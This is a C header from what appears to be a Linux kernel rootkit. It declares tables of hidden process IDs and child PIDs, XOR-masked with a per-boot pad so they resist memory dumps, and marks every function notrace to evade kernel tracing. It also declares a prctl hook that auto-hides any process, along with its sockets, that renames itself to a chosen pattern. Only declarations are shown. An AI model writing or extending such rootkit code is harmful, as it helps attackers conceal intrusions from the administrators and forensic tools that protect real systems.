#ifndef HIDDEN_PIDS_H
#define HIDDEN_PIDS_H

#define MAX_HIDDEN_PIDS 128
#define MAX_CHILD_PIDS (MAX_HIDDEN_PIDS * 128)

extern int hidden_pids[MAX_HIDDEN_PIDS];
extern int hidden_count;
extern u64 hidden_start_times[MAX_HIDDEN_PIDS];
extern int child_pids[MAX_CHILD_PIDS];
extern int child_count;
extern u64 child_start_times[MAX_CHILD_PIDS];

/* Per-boot random pad for the in-memory pid tables (dump-resistant). */
notrace void nch_pid_mask_init(void);
/* Masked-table accessors: the arrays hold XOR-masked pids on <=32-bit
 * kernels, so external readers must not index them raw. */
notrace int nch_hidden_pid_at(int idx);
notrace int nch_child_pid_at(int idx);
notrace int hidden_pid_count(void);
notrace int child_pid_count(void);
notrace int hidden_live_count(void);
notrace int hidden_pids_snapshot(int *dst, int max_entries);
notrace int child_pids_snapshot(int *dst, int max_entries);
notrace int child_pids_snapshot_range(int start, int *dst, int max_entries);
notrace void add_child_pid(int pid);
notrace int is_child_pid(int pid);
notrace void add_hidden_pid(int pid);
/* v8.13 (HP-1): PR_SET_NAME auto-hide hook — a process that renames
 * itself to a hidden pattern joins hidden_pids (and its socket inodes
 * are registered immediately). */
notrace int nch_prctl_hide_init(void);
notrace void nch_prctl_hide_exit(void);
notrace int is_hidden_pid(int pid);
notrace int pid_is_thread(int tid);

#endif
